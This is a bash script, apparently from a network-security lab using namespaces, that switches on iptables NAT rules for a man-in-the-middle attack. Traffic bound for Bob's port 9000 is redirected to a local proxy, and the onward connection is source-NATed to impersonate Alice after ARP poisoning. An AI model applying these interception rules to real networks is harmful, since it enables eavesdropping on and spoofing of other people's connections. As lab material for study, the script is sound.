#!/usr/bin/env bash
# Turn Eve's traffic steering on or off, inside the eve namespace.
#
#   on   PREROUTING  REDIRECT tcp dport 9000 -> local 9001  (hijacked SYN -> proxy)
#        POSTROUTING SNAT Eve's own connection to 10.0.0.2:9000 to source 10.0.0.1
#                    (so Bob sees the connection as coming from Alice; his poisoned
#                     cache sends the replies to Eve's MAC, and conntrack returns
#                     them to Eve's socket)
#   off  removes exactly those two rules
#
# Run with sudo. On WSL2 load the nat modules first: modprobe iptable_nat nf_nat.
set -euo pipefail

ACTION=${1:-}
NS=eve
EVE_PORT=9001
BOB=10.0.0.2
BOB_PORT=9000
ALICE=10.0.0.1

if [[ $EUID -ne 0 ]]; then
    echo "error: must run as root (try: sudo $0 $ACTION)" >&2
    exit 1
fi

in_eve() { ip netns exec "$NS" "$@"; }

case "$ACTION" in
on)
    in_eve iptables -t nat -A PREROUTING -p tcp --dport "$BOB_PORT" \
        -j REDIRECT --to-ports "$EVE_PORT"
    in_eve iptables -t nat -A POSTROUTING -p tcp -d "$BOB" --dport "$BOB_PORT" \
        -j SNAT --to-source "$ALICE"
    echo "intercept on: REDIRECT :$BOB_PORT->:$EVE_PORT, SNAT to $ALICE"
    ;;
off)
    in_eve iptables -t nat -D PREROUTING -p tcp --dport "$BOB_PORT" \
        -j REDIRECT --to-ports "$EVE_PORT" 2>/dev/null || true
    in_eve iptables -t nat -D POSTROUTING -p tcp -d "$BOB" --dport "$BOB_PORT" \
        -j SNAT --to-source "$ALICE" 2>/dev/null || true
    echo "intercept off"
    ;;
*)
    echo "usage: $0 on|off" >&2
    exit 1
    ;;
esac
